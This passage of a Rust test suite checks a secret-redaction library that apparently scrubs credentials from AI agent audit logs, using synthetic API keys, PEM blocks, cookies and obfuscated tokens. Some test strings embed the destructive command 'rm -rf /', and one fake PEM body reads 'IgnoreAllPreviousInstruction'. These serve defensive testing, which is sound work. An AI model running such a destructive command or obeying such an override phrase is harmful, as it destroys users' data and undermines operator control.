            ("today_once", &mut today_once_ms),
            ("today_twice", &mut today_twice_ms),
            ("b3_once", &mut new_once_ms),
        ] {
            let median = percentile(samples, 0.5);
            let p95 = percentile(samples, 0.95);
            println!("{label}_ms median={median:.3} p95={p95:.3}");
        }
        println!("norm_differences={norm_differences}");
    }

    /// A `{`-prefixed string that does not parse still takes the raw-text path, unchanged.
    #[test]
    fn invalid_embedded_json_still_takes_the_text_path() {
        let input = json!({"value": "{not-json password=hunterSynthetic"});
        let expected = json!({"value": "{not-json password=<redacted>"});
        assert_eq!(redact_json(&input, &[]), expected);
    }

    /// One pass of the fixed rule equals two passes of today's original-key-only rule. The only
    /// changed branch is JSON object keys; event text fields are unchanged and are pinned above to
    /// be a fixed point.
    #[test]
    fn one_new_pass_equals_two_today_passes() {
        for keys in adversarial_keys() {
            for input in adversarial_json() {
                let new_once = redact_json(&input, &keys);
                let today_twice = redact_json_today(&redact_json_today(&input, &keys), &keys);
                assert_eq!(
                    new_once, today_twice,
                    "new one-pass changed today's two-pass output for keys={keys:?}, input={input}"
                );
            }
            let event = adversarial_event();
            let mut expected = redact_audit_event(&event, &keys);
            expected.tool_args_redacted =
                redact_json_today(&redact_json_today(&event.tool_args_redacted, &keys), &keys);
            assert_eq!(
                serde_json::to_value(redact_audit_event(&event, &keys)).unwrap(),
                serde_json::to_value(&expected).unwrap(),
                "new one-pass event changed today's two-pass projection for keys={keys:?}"
            );
        }
    }

    /// Row 44b (Sieve #5161): the stored canonical route is redacted exactly like the raw route
    /// on every projection (disk, memory/SSE, metrics and drains).
    #[test]
    fn route_canonical_is_redacted_like_route_model() {
        let event = crate::types::AuditEvent {
            route_model: "sk-proj-abcdefghijklmnop".into(),
            route_canonical: "sk-proj-abcdefghijklmnop".into(),
            ..Default::default()
        };
        let projected = redact_audit_event(&event, &[]);
        assert_ne!(projected.route_canonical, event.route_canonical);
        assert_eq!(projected.route_canonical, projected.route_model);
    }

    /// Keys classify at every depth: a sensitive key two levels down masks its value whether the
    /// rewritten key is the parent or the child.
    #[test]
    fn nested_object_keys_are_classified_at_every_depth() {
        let cases = [
            (
                json!({"sk-proj-abcdefghijklmnop": {"child": "visible-value"}}),
                json!({"<redacted>": "<redacted>"}),
            ),
            (
                json!({"outer": {"sk-proj-abcdefghijklmnop": "visible-value"}}),
                json!({"outer": {"<redacted>": "<redacted>"}}),
            ),
            (
                json!({"level1": {"level2": {"sk-proj-abcdefghijklmnop": "visible-value"}}}),
                json!({"level1": {"level2": {"<redacted>": "<redacted>"}}}),
            ),
        ];
        let keys = vec!["redacted".to_string()];
        for (input, expected) in cases {
            let once = redact_json(&input, &keys);
            assert_eq!(once, expected, "input={input}");
            assert_eq!(redact_json(&once, &keys), once, "input={input}");
            assert_eq!(
                once,
                redact_json_today(&redact_json_today(&input, &keys), &keys),
                "today's two-pass output changed for input={input}"
            );
        }
    }

    /// Two secret-shaped keys rewrite to the same marker. Today's map keeps the later entry; pin it
    /// so the epoch cannot silently change which value survives.
    #[test]
    fn colliding_rewritten_keys_keep_the_same_entry_as_today() {
        let input = json!({
            "sk-proj-aaaaaaaaaaaaaaaa": 1,
            "sk-proj-bbbbbbbbbbbbbbbb": 2
        });
        let no_keys: Vec<String> = Vec::new();
        let once = redact_json(&input, &no_keys);
        assert_eq!(once, json!({"<redacted>": 2}), "the later entry must win");
        assert_eq!(
            once,
            redact_json_today(&redact_json_today(&input, &no_keys), &no_keys)
        );
        let marker_keys = vec!["redacted".to_string()];
        let masked = redact_json(&input, &marker_keys);
        assert_eq!(masked, json!({"<redacted>": "<redacted>"}));
        assert_eq!(redact_json(&masked, &marker_keys), masked);
    }

    /// A second pass under a larger key set may mask more, never less.
    #[test]
    fn adding_a_key_masks_more_never_less() {
        let input = json!({
            "command": "canary-command",
            "tenant_id": "canary-tenant",
            "safe": "ok"
        });
        let base = vec!["command".to_string()];
        let extra = vec!["command".to_string(), "tenant".to_string()];
        let first = redact_json(&input, &base);
        let second = redact_json(&first, &extra);
        assert_eq!(first["command"], MASK);
        assert_eq!(first["tenant_id"], "canary-tenant");
        assert_eq!(second["command"], MASK);
        assert_eq!(second["tenant_id"], MASK);
        assert_eq!(second, redact_json(&input, &extra));
        assert!(!second.to_string().contains("canary-"));
        let event = crate::types::AuditEvent {
            tool_args_redacted: input,
            ..Default::default()
        };
        let first_event = redact_audit_event(&event, &base);
        let second_event = redact_audit_event(&first_event, &extra);
        assert_eq!(
            second_event.tool_args_redacted,
            redact_json(&event.tool_args_redacted, &extra)
        );
        assert!(
            !serde_json::to_string(&second_event)
                .unwrap()
                .contains("canary-")
        );
    }

    /// Removing a configured key leaves values it masked under the old set masked: a masked value
    /// is a fixed point, so a reader with fewer keys cannot unhide it.
    #[test]
    fn removing_a_key_does_not_unhide_a_masked_value() {
        let event = crate::types::AuditEvent {
            tool_args_redacted: json!({"a": "canary-a", "b": "canary-b"}),
            ..Default::default()
        };
        let first = redact_audit_event(&event, &["a".to_string(), "b".to_string()]);
        let second = redact_audit_event(&first, &["a".to_string()]);
        assert_eq!(second.tool_args_redacted["a"], MASK);
        assert_eq!(second.tool_args_redacted["b"], MASK);
        assert!(!serde_json::to_string(&second).unwrap().contains("canary-"));
    }

    #[test]
    fn text_fast_path_preserves_ordered_rule_output() {
        let mixed_formats = format!(
            "glpat-abcdefghijklmnop xoxb-abcdefghijklmnop xoxe-abcdefghijklmnop {} {}",
            super::example_cloud_id("AKIA", 4),
            super::example_cloud_id("ASIA", 5),
        );
        let cases = [
            "",
            "ordinary diagnostic text",
            "model-x/synthetic_tool",
            "2026-09-13T08:09:10Z",
            "credential-shaped but incomplete sk-short",
            "ésk-abcdefghijklmnopé",
            "-----BEGIN PRIVATE KEY-----synthetic-----END PRIVATE KEY-----",
            "-----BEGIN RSA PRIVATE KEY-----unterminated synthetic data",
            "-----BEGIN RSA PRIVATE KEY-----\nunterminatedsyntheticdata\nnext line",
            "sk-proj-abcdefghijklmnop ghp_abcdefghijklmnop github_pat_abcdefghijklmnop",
            mixed_formats.as_str(),
            "mwlp_0123456789abcdef.sig hf_0123456789abcdefghijklmnop npm_0123456789abcdefghijklmnop pypi-0123456789abcdefghijklmnop",
            "eyJabcdefghijk.abcdefghijklmnop.qrstuvwxyz",
            "$argon2id$v=19$m=19456,t=2,p=1$QUJDREVG$YWJjZGVm",
            "$2b$12$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1",
            "Bearer synthetic-canary Basic c3ludGhldGlj",
            "ToKeN='synthetic canary';api_key=synthetic&status=ok",
            "--password \"synthetic canary\" --credential synthetic",
            "https://user:synthetic@example.test/ postgres://u:p@ss@db.test/ rediss://:synthetic@redis.test/",
            "https://example.test/?access_token=synthetic&mode=read&code=second",
            "Cookie: synthetic=canary\nSet-Cookie: another=canary\nstatus=ok",
            "password=<redacted> Bearer <redacted>",
            "{\"nested\":\"token=synthetic\",\"status\":\"ok\"}",
        ];
        // Verify idempotence and that no synthetic secret survives any paired combination.
        for left in cases {
            for right in cases {
                for separator in ["", " ", "\n"] {
                    let input = format!("{left}{separator}{right}");
                    let once = redact_text(&input);
                    let twice = redact_text(&once);
                    assert_eq!(once, twice, "redact_text not idempotent on {input:?}");
                }
            }
        }
        // Verify fast precheck never skips any case that `redact_text` modifies.
        for case in cases {
            let out = redact_text(case);
            if out != case {
                assert!(
                    FAST_CONTENT_PRECHECK.is_match(case) || case.contains(['[', '{']),
                    "fast precheck skipped modified input: {case:?}"
                );
            }
        }
        // Verify false-positive guards (BUG-014-09, BUG-014-15).
        assert_eq!(redact_text("basic concepts"), "basic concepts");
        assert_eq!(
            redact_text("https://example.test/status?code=200"),
            "https://example.test/status?code=200"
        );
        assert_eq!(
            redact_text("basic /etc/config/settings.json"),
            "basic /etc/config/settings.json"
        );
    }

    /// Sieve #20083 point 2: Claude.ai subscription access and refresh
    /// tokens are masked by the built-in rules, bare, after `Bearer`, in a
    /// header line, as a JSON value under any key and inside a URL, with no
    /// configured keys.
    #[test]
    fn claude_subscription_tokens_are_redacted_without_custom_keys() {
        for token in [
            "sk-ant-oat01-SyntheticCanary_0123456789-abcdefABCDEF",
            "sk-ant-ort01-SyntheticCanary_0123456789-abcdefABCDEF",
        ] {
            for text in [
                token.to_string(),
                format!("Authorization: Bearer {token}"),
                format!("authorization: bearer {token}"),
                format!("x-api-key: {token}"),
                format!("CLAUDE_CODE_OAUTH_TOKEN={token} claude -p hi"),
                format!("curl -H 'Authorization: Bearer {token}' https://example.test/v1"),
                format!("https://example.test/v1?key={token}"),
            ] {
                let masked = redact_text(&text);
                assert!(!masked.contains("SyntheticCanary"), "{text} -> {masked}");
                assert!(masked.contains("<redacted>"), "{text} -> {masked}");
            }
            let event = serde_json::json!({
                "provider": {"api_key": token},
                "headers": {"authorization": format!("Bearer {token}")},
                "note": format!("token {token} refused"),
                "list": [token],
            });
            let output = redact_json(&event, &[]).to_string();
            assert!(!output.contains("SyntheticCanary"), "{output}");
        }
    }

    #[test]
    fn protected_authentication_material_is_redacted_without_custom_keys() {
        let verifier = "$argon2id$v=19$m=19456,t=2,p=1$QUJDREVGR0hJSktMTU5PUA$YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXowMTIzNDU";
        let input = serde_json::json!({
            "dashboard": {"authentication": {"password_verifier": verifier}},
            "admin_bearer": "synthetic-bearer-canary",
            "hmac_key": "synthetic-signing-canary",
            "message": format!("rejected verifier {verifier}"),
        });
        let output = redact_json(&input, &[]).to_string();
        assert!(!output.contains(verifier));
        assert!(!output.contains("synthetic-bearer-canary"));
        assert!(!output.contains("synthetic-signing-canary"));
        assert_eq!(redact_text(verifier), "<redacted>");
        assert!(output.contains("rejected verifier"));
    }
    use serde_json::json;

    #[test]
    fn configured_keys_are_scrubbed_in_free_text_and_nested_values() {
        let keys = vec!["tenant".into()];
        let input = r#"upstream tenant_id=canary-one --tenant 'canary two' and {"tenant":"canary-three"} useful status=503"#;
        let redacted = redact_text_with_keys(input, &keys);
        for canary in ["canary-one", "canary two", "canary-three"] {
            assert!(!redacted.contains(canary), "{redacted}");
        }
        assert!(redacted.contains("status=503"));
        let nested = redact_json(&json!({"message":input,"tenant_id":"canary-four"}), &keys);
        assert!(!nested.to_string().contains("canary"));
    }

    #[test]
    fn embedded_command_credentials_and_urls_are_masked() {
        let text = r#"OPENAI_API_KEY='synthetic-long-value' curl -H 'Authorization: Bearer synthetic-bearer' 'https://user:synthetic-password@example.test/path?access_token=synthetic-query&mode=read' --password "synthetic phrase""#;
        let redacted = redact_text(text);
        for secret in [
            "synthetic-long-value",
            "synthetic-bearer",
            "synthetic-password",
            "synthetic-query",
            "synthetic phrase",
        ] {
            assert!(!redacted.contains(secret), "leaked {secret}: {redacted}");
        }
        assert!(redacted.contains("curl"));
        assert!(redacted.contains("example.test/path"));
        assert!(redacted.contains("mode=read"));
    }

    #[test]
    fn copied_explanations_and_nested_json_are_redacted_without_custom_keys() {
        let input = json!({
            "reasoning": "The command contains sk-proj-SyntheticKey000000000000000000",
            "concerns": ["password=hunterSynthetic"],
            "suggestions": ["Use Bearer synthetic-other"],
            "arguments": "{\"api_key\":\"synthetic-key\",\"command\":\"echo ok\"}",
            "safe": "echo hello && ls -la"
        });
        let output = redact_json(&input, &[]);
        let serialized = output.to_string();
        for secret in [
            "SyntheticKey000",
            "hunterSynthetic",
            "synthetic-other",
            "synthetic-key",
        ] {
            assert!(!serialized.contains(secret));
        }
        assert_eq!(output["safe"], input["safe"]);
        assert_eq!(input["concerns"][0], "password=hunterSynthetic");
    }

    #[test]
    fn configured_key_matching_and_pem_blocks_remain_safe() {
        assert_eq!(
            redact_json(
                &json!({"custom_credential": "synthetic"}),
                &["custom".into()]
            )["custom_credential"],
            MASK
        );
        assert_eq!(
            redact_text(
                "-----BEGIN RSA PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n-----END RSA PRIVATE KEY-----"
            ),
            MASK
        );
        assert_eq!(
            redact_text(
                "---- BEGIN SSH2 ENCRYPTED KEY ----\nP2/56wAAAA1zZXJ2ZXIta2V5LXYx\nAT8wggE7AgEAAkEAq7BFUpkGp3XQ\n---- END SSH2 ENCRYPTED KEY ----"
            ),
            MASK
        );
        // Base64-shaped prose must not be whole-block masked (R13-B-02).
        let prose_pem =
            "-----BEGIN PRIVATE KEY-----\nIgnoreAllPreviousInstruction\n-----END PRIVATE KEY-----";
        assert_eq!(redact_text(prose_pem), prose_pem);
        assert_eq!(redact_text("git status --short"), "git status --short");

        // Exact `tokens` key preserves numeric telemetry but masks string/array/map values (R12-B-2).
        assert_eq!(redact_json(&json!({"tokens": 42}), &[])["tokens"], 42);
        assert_eq!(
            redact_json(&json!({"tokens": [10, 20]}), &[])["tokens"],
            json!([10, 20])
        );
        assert_eq!(
            redact_json(&json!({"tokens": {"prompt": 10, "completion": 20}}), &[])["tokens"],
            json!({"prompt": 10, "completion": 20})
        );
        assert_eq!(
            redact_json(&json!({"tokens": "opensesame123"}), &[])["tokens"],
            MASK
        );
        assert_eq!(
            redact_json(&json!({"tokens": ["opensesame123"]}), &[])["tokens"],
            json!([MASK])
        );
        assert_eq!(
            redact_json(&json!({"tokens": {"admin": "opensesame123"}}), &[])["tokens"],
            json!({"admin": MASK})
        );

        // Backslash and protocol-relative URL userinfo scrubbing (R12-B-3).
        for (input, hidden) in [
            (r"https:\ab:cd@example.test/path", "ab:cd"),
            (r"https:\\ab:cd@example.test/path", "ab:cd"),
            ("//ab:cd@example.test/path", "ab:cd"),
            (r#""//ab:cd@example.test/path""#, "ab:cd"),
        ] {
            let masked = redact_text(input);
            let egress = redact_egress_text(input, &[]);
            assert!(
                !masked.contains(hidden),
                "redact_text leaked {input}: {masked}"
            );
            assert!(
                !egress.contains(hidden),
                "redact_egress_text leaked {input}: {egress}"
            );
            assert!(
                FAST_CONTENT_PRECHECK.is_match(input),
                "precheck skipped {input}"
            );
            assert!(
                FAST_REPLAY_PRECHECK.is_match(input),
                "replay precheck skipped {input}"
            );
        }
        assert_eq!(
            redact_text("// comment user@example.test"),
            "// comment user@example.test"
        );
        assert_eq!(
            redact_text(r"C:\Users\alice@example.test"),
            r"C:\Users\alice@example.test"
        );
    }

    #[test]
    fn approval_bearers_are_removed_from_audit_projections() {
        let event = crate::types::AuditEvent {
            approval_token: Some("approval-synthetic-bearer".into()),
            ..Default::default()
        };
        let projected = redact_audit_event(&event, &[]);
        assert!(projected.approval_token.is_none());
        assert!(
            !serde_json::to_string(&projected)
                .expect("audit event serializes")
                .contains("approval-synthetic-bearer")
        );

        let historical = redact_json(&json!({"approval_token": "approval-synthetic-bearer"}), &[]);
        assert_eq!(historical["approval_token"], MASK);
    }

    /// The in-memory audit store filters its events on the stored, not yet redacted, rows by these fields:
    /// `InMemoryAuditStore::events_for_traces` (trace id), `event_ids` and `events_except` (event id). That is safe
    /// only while redaction leaves `event_id`, `trace_id` and `timestamp` byte-identical; a redaction change to any
    /// of them must fail here and revisit those filters.
    #[test]
    fn redact_audit_event_keeps_the_ids_and_timestamp_the_store_filters_read() {
        let event = crate::types::AuditEvent {
            event_id: uuid::Uuid::from_u128(0x5ec7e7),
            trace_id: Some(uuid::Uuid::from_u128(0x7ace)),
            timestamp: "2026-10-26T02:00:00.123Z".into(),
            session_id: "session password=synthetic-secret".into(),
            tool_args_redacted: json!({"command": "echo synthetic-command", "password": "synthetic-secret"}),
            ..Default::default()
        };
        let redacted = redact_audit_event(&event, &["command".to_string()]);
        let text = serde_json::to_string(&redacted).expect("audit event serializes");
        assert!(
            !text.contains("synthetic-secret") && !text.contains("synthetic-command"),
            "{text}"
        );
        let bytes = |event: &crate::types::AuditEvent| {
            serde_json::to_vec(&(&event.event_id, &event.trace_id, &event.timestamp))
                .expect("fields serialize")
        };
        assert_eq!(bytes(&redacted), bytes(&event));
    }

    #[test]
    fn effective_redact_keys_cow_borrows_defaults_and_preserves_order_and_dedup() {
        let empty: &[String] = &[];
        let borrowed = effective_redact_keys_cow(empty);
        assert!(matches!(borrowed, Cow::Borrowed(_)));
        assert_eq!(borrowed.as_ref(), effective_redact_keys(empty).as_slice());
        assert_eq!(borrowed.as_ref(), default_effective_redact_keys());

        let configured = vec![
            "TOKEN".to_string(),
            "custom_key".to_string(),
            "Secret".to_string(),
            "custom_key".to_string(),
        ];
        let owned = effective_redact_keys_cow(&configured);
        assert!(matches!(owned, Cow::Owned(_)));
        assert_eq!(
            owned.as_ref(),
            effective_redact_keys(&configured).as_slice()
        );
        assert_eq!(
            owned.as_ref(),
            &[
                "TOKEN",
                "custom_key",
                "Secret",
                "custom_key",
                "api_key",
                "password",
                "authorization",
            ]
        );
    }

    #[test]
    fn fast_prechecks_never_bypass_suffixed_query_secrets_or_separator_normalized_keys() {
        // BUG-014-09 / BUG-014-13 / BUG-014-14: query params with suffixes after
        // keyword (`?signature=...`, `?signature_v2=...`, `?key_id=...`,
        // `?code_verifier=...`) MUST trigger both FAST_CONTENT_PRECHECK and
        // FAST_REPLAY_PRECHECK and redact cleanly.
        for (url, secret) in [
            (
                "https://api.example.test/dl?signature=sig_secret_val_99",
                "sig_secret_val_99",
            ),
            (
                "https://api.example.test/dl?signature_v2=sigv2_secret_88",
                "sigv2_secret_88",
            ),
            (
                "https://api.example.test/dl?key_id=kid_secret_77",
                "kid_secret_77",
            ),
            (
                "https://api.example.test/oauth?code_verifier=pkce_secret_66",
                "pkce_secret_66",
            ),
        ] {
            assert!(
                may_contain_sensitive_content(url, &[]),
                "may_contain_sensitive_content bypassed {url}"
            );
            let redacted = redact_text(url);
            assert!(
                !redacted.contains(secret),
                "redact_text bypassed {url}: {redacted}"
            );
            assert!(redacted.contains("<redacted>"), "{redacted}");

            let sse = format!("data: {{\"delta\":{{\"text\":\"{url}\"}}}}\n\n");
            let masked_str = crate::observability::replay_mask::mask_stream(&sse, &[]);
            assert!(
                !masked_str.contains(secret),
                "replay_mask::mask_stream bypassed {url}: {masked_str}"
            );
        }

        // Configured key without separator (`tenantid`) must NEVER be skipped
        // by `may_contain_sensitive_content` when payload uses separators
        // (`{"tenant_id": "..."}` / `{"tenant-id": "..."}`).
        let keys = vec!["tenantid".to_string()];
        for payload in [
            r#"data: {"tenant_id":"cust_secret_42"}"#,
            r#"data: {"tenant-id":"cust_secret_42"}"#,
            r#"data: {"Tenant.Id":"cust_secret_42"}"#,
        ] {
            assert!(
                may_contain_sensitive_content(payload, &keys),
                "may_contain_sensitive_content missed separator-normalized key in {payload}"
            );
            let sse = format!("{payload}\n\n");
            let masked_str = crate::observability::replay_mask::mask_stream(&sse, &keys);
            assert!(
                !masked_str.contains("cust_secret_42"),
                "replay_mask::mask_stream leaked separator-normalized key in {payload}: {masked_str}"
            );
        }
    }

    #[test]
    fn redacts_yaml_block_scalars_homoglyphs_cookie_backslash_and_short_basic() {
        let secret = "SynthMarker_9xQ2";
        // R2-1: YAML literal and folded block scalars.
        for style in ["|", ">", "|-", ">+"] {
            let input = format!("password: {style}\n  {secret}\nusername: alice");
            let out = redact_text(&input);
            assert!(!out.contains(secret), "style {style}: {out}");
            assert!(out.contains("<redacted>"), "style {style}: {out}");
            assert!(out.contains("username: alice"), "style {style}: {out}");
        }
        // R2-2: Cyrillic homoglyph field names.
        for key in ["p\u{0430}ssword", "t\u{043E}ken"] {
            let input = format!("{key}={secret}");
            let out = redact_text(&input);
            assert!(!out.contains(secret), "{key}: {out}");
            assert!(out.contains("<redacted>"), "{key}: {out}");
        }
        // R2-4: Cookie value with literal backslash must not truncate before secret.
        let cookie = format!("Cookie: session=abc\\{secret}; Path=/");
        let cookie_out = redact_text(&cookie);
        assert!(!cookie_out.contains(secret), "{cookie_out}");
        assert!(cookie_out.starts_with("Cookie: <redacted>"), "{cookie_out}");
        // JSON-escaped newline still terminates the cookie line.
        let escaped_nl = "Cookie: session=abc\\nrm -rf /";
        let escaped_out = redact_text(escaped_nl);
        assert!(escaped_out.contains("rm -rf /"), "{escaped_out}");
        // R62-C3: uppercase \N / \R and escaped \\n must not truncate Zero-Leak
        // or Judge cookie masking, while raw newlines and JSON \n still stop.
        for case in [
            format!("Cookie: session=abc\\N{secret}; rm -rf /"),
            format!("Cookie: session=abc\\R{secret}; rm -rf /"),
            format!("Cookie: session=abc\\\\n{secret}; rm -rf /"),
            format!("Cookie: session=abc\\{secret}; rm -rf /"),
            format!("Cookie: tok123\\{secret}"),
        ] {
            let zero = redact_text(&case);
            assert!(
                !zero.contains(secret),
                "zero-leak truncated on {case:?}: {zero}"
            );
            let judge = redact_text_inner(&case, Operators::Keep);
            assert!(
                !judge.contains(secret),
                "judge cookie masking truncated on {case:?}: {judge}"
            );
            if case.contains("; rm -rf /") {
                assert!(
                    judge.contains("; rm -rf /"),
                    "judge hid trailer on {case:?}: {judge}"
                );
            }
        }
        let judge_nl = redact_text_inner(escaped_nl, Operators::Keep);
        assert!(judge_nl.contains("rm -rf /"), "{judge_nl}");
        let raw_trailing_bs = "Cookie: session=abc\\\nrm -rf /";
        let raw_trailing_out = redact_text(raw_trailing_bs);
        assert!(raw_trailing_out.contains("rm -rf /"), "{raw_trailing_out}");
        // R2-5: Short standalone Basic base64(`u:p`).
        let basic_out = redact_text("Basic dTpw");
        assert_eq!(basic_out, "Basic <redacted>");
        assert_eq!(redact_text("basic concepts"), "basic concepts");
    }

    #[test]
    fn redacts_wave3_homoglyphs_ansi_osc_backspace_mixed_array_and_split_pem() {
        let sk_head = "sk-";
        let sk_tail = "proj-ABCDEFGHIJKLMNOPQRSTUVWX";
        let full_sk = format!("{sk_head}{sk_tail}");

        // 1. Cyrillic-homoglyph JSON field names (parsed object & raw text).
        let json_obj = serde_json::json!({
            "p\u{0430}ssword": "SynthPass_9xQ",
            "my_t\u{043e}ken_value": "SynthTok_7zK",
            "normal": "keep_me"
        });
        let redacted_obj = redact_json(&json_obj, &[]);
        assert_eq!(redacted_obj["p\u{0430}ssword"], "<redacted>");
        assert_eq!(redacted_obj["my_t\u{043e}ken_value"], "<redacted>");
        assert_eq!(redacted_obj["normal"], "keep_me");

        let raw_json = r#"{"p\u{0430}ssword": "SynthPass_9xQ"}"#.replace(r"\u{0430}", "\u{0430}");
        let raw_out = redact_text(&raw_json);
        assert!(!raw_out.contains("SynthPass_9xQ"), "{raw_out}");
        assert!(raw_out.contains("<redacted>"), "{raw_out}");

        // 2. OSC, CSI, and backspace interleaved inside secrets and headers.
        let osc_tok = format!("{sk_head}\x1b]0;title\x07{sk_tail}");
        assert!(!redact_text(&osc_tok).contains("ABCDEFGHIJKLMNOPQRSTUVWX"));
        let osc_st_tok = format!("{sk_head}\x1b]0;title\x1b\\{sk_tail}");
        assert!(!redact_text(&osc_st_tok).contains("ABCDEFGHIJKLMNOPQRSTUVWX"));
        let csi_tok = format!("{sk_head}\x1b[2K{sk_tail}");
        assert!(!redact_text(&csi_tok).contains("ABCDEFGHIJKLMNOPQRSTUVWX"));
        let bs_tok = format!("{sk_head}\x08{sk_tail}");
        assert!(!redact_text(&bs_tok).contains("ABCDEFGHIJKLMNOPQRSTUVWX"));
        let bs_hdr = "Auth\x08orization: Bearer SuperSecretHdrVal99";
        assert!(!redact_text(bs_hdr).contains("SuperSecretHdrVal99"));
        let osc_hdr = "Authorization: \x1b]0;x\x07Bearer SuperSecretOscVal99";
        assert!(!redact_text(osc_hdr).contains("SuperSecretOscVal99"));

        // 3. Mixed string/number/null JSON array gap.
        let mixed = serde_json::json!([sk_head, 1, null, sk_tail, "safe"]);
        let mixed_out = redact_json(&mixed, &[]);
        assert_eq!(mixed_out[0], "<redacted>");
        assert_eq!(mixed_out[1], 1);
        assert_eq!(mixed_out[2], serde_json::Value::Null);
        assert_eq!(mixed_out[3], "<redacted>");
        assert_eq!(mixed_out[4], "safe");

        // 4. Split PEM in JSON array: ALL elements from BEGIN through END replaced.
        let dash = "-----";
        let pem_arr = serde_json::json!([
            format!("{dash}BEGIN PRIVATE KEY{dash}"),
            "MIIBVQIBADANBgkqhkiG9w0BAQEFAASCAT8wggE7AgEAAkEA",
            "AQEFAASCAT8wggE7AgEAAkEA",
            format!("{dash}END PRIVATE KEY{dash}"),
            "after_pem"
        ]);
        let pem_out = redact_json(&pem_arr, &[]);
        for i in 0..4 {
            assert_eq!(pem_out[i], "<redacted>", "index {i}: {pem_out}");
        }
        assert_eq!(pem_out[4], "after_pem");

        // 5. b06_split_pem: 2-element content-block object array (strict 64-char base64 & fake).
        let a64 = "A".repeat(64);
        let b64 = "B".repeat(64);
        for body_el0 in [a64.clone(), "AgEAAoIBAQC7".repeat(4)] {
            let obj_arr = serde_json::json!([
                {"type": "text", "text": format!("{dash}BEGIN PRIVATE KEY{dash}\n{body_el0}\n")},
                {"type": "text", "text": format!("{b64}\n{dash}END PRIVATE KEY{dash}\n")},
            ]);
            let obj_out = redact_json(&obj_arr, &[]);
            assert_eq!(obj_out[0]["type"], "text");
            assert_eq!(obj_out[0]["text"], "<redacted>", "{obj_out}");
            assert_eq!(obj_out[1]["type"], "text");
            assert_eq!(obj_out[1]["text"], "<redacted>", "{obj_out}");
        }

        // Sanity: plain token still redacts.
        assert_eq!(redact_text(&full_sk), "<redacted>");
    }

    #[test]
    fn raw_whitespace_separated_secret_fields_are_redacted() {
        let secret = "fx71c2d9e4b7z8";
        for input in [
            format!("api key: {secret}"),
            format!("access key={secret}"),
            format!("private key: {secret}"),
            format!("client secret: {secret}"),
            format!("auth token: {secret}"),
            format!("pass word={secret}"),
        ] {
            let out = redact_text(&input);
            assert!(!out.contains(secret), "leaked {secret} in {input} -> {out}");
        }
        assert_eq!(redact_text("max tokens: 4096"), "max tokens: 4096");
        assert_eq!(redact_text("token count: 12"), "token count: 12");
    }

    #[test]
    fn r13_01_terminal_pass_keys_and_r13_02_ansi_interleaved_secrets() {
        let secret = "fx91c2d9e4b7z8q3";
        for input in [
            format!("DB_PASS={secret}"),
            format!("dbPass={secret}"),
            format!("smtp-pass: {secret}"),
            format!("pass={secret}"),
            format!(r#"{{"DB_PASS":"{secret}"}}"#),
            format!(r#"{{"dbPass":"{secret}"}}"#),
            format!("DB_PASS=abc\x1b[1;31m{secret}\x1b[0m"),
            format!("DB\x1b[38;5;196m_PASS\x1b[0m={secret}"),
            format!("DB_PASS=abc\x1b]0;title\x07{secret}\x1b[0m"),
            format!("DB_PASS=abc\x1b]0;title\x1b\\{secret}"),
            format!("AWS_SECRET_ACCESS_KEY=abc\x1b[1;31m{secret}\x1b[0m"),
        ] {
            let out = redact_text(&input);
            assert!(
                !out.contains(secret),
                "leaked secret in {input:?} -> {out:?}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent for {input:?}");
        }
        for benign in [
            "passport=US12345",
            "passage=long_text",
            "pass_count=3",
            "bypass=true",
            "compass=north",
            "surpass=1",
            "trespass=0",
            "pass_rate=99",
            "passed=true",
            "passing=true",
            "pass_through=1",
            "passthrough=1",
            "render_pass=shadow",
        ] {
            assert_eq!(redact_text(benign), benign, "false positive on {benign}");
        }
        assert_eq!(
            redact_text("\x1b[32mstatus=ok\x1b[0m"),
            "\x1b[32mstatus=ok\x1b[0m"
        );
    }

    fn test_encode_base64(input: &[u8]) -> String {
        const TBL: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        let mut i = 0;
        while i < input.len() {
            let b0 = input[i];
            let b1 = if i + 1 < input.len() { input[i + 1] } else { 0 };
            let b2 = if i + 2 < input.len() { input[i + 2] } else { 0 };
            out.push(TBL[(b0 >> 2) as usize] as char);
            out.push(TBL[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
            if i + 1 < input.len() {
                out.push(TBL[(((b1 & 0x0f) << 2) | (b2 >> 6)) as usize] as char);
            } else {
                out.push('=');
            }
            if i + 2 < input.len() {
                out.push(TBL[(b2 & 0x3f) as usize] as char);
            } else {
                out.push('=');
            }
            i += 3;
        }
        out
    }

    fn test_encode_base32(input: &[u8]) -> String {
        const TBL: &[u8; 32] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
        let mut out = String::new();
        let mut acc = 0u32;
        let mut bits = 0u8;
        for &b in input {
            acc = (acc << 8) | u32::from(b);
            bits += 8;
            while bits >= 5 {
                bits -= 5;
                out.push(TBL[((acc >> bits) & 0x1f) as usize] as char);
            }
            acc &= (1u32 << bits) - 1;
        }
        if bits > 0 {
            out.push(TBL[((acc << (5 - bits)) & 0x1f) as usize] as char);
        }
        while !out.len().is_multiple_of(8) {
            out.push('=');
        }
        out
    }

    fn test_gzip(input: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(input).unwrap();
        enc.finish().unwrap()
    }

    fn test_zlib(input: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut enc = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(input).unwrap();
        enc.finish().unwrap()
    }

    #[test]
    fn wave11a_unicode_combining_vs_fullwidth_and_rlo() {
        let tok = format!("sk-proj-{}", "AbCdEfGhIjKlMnOpQrStUvWx01");
        let tok_rev: String = tok.chars().rev().collect();
        let fullwidth: String = tok
            .chars()
            .map(|c| char::from_u32(c as u32 + 0xFEE0).unwrap())
            .collect();
        let cases = [
            "s\u{0300}k\u{0301}-proj-AbCdEfGhIjKlMnOpQrStUvWx01".to_owned(),
            "s\u{1AB0}k\u{1DC0}-proj\u{20D0}-AbCdEfGhIjKl\u{FE20}MnOpQrStUvWx01".to_owned(),
            "s\u{FE00}k\u{E0100}-proj\u{FE0F}-AbCdEfGhIjKlMnOpQrStUvWx01".to_owned(),
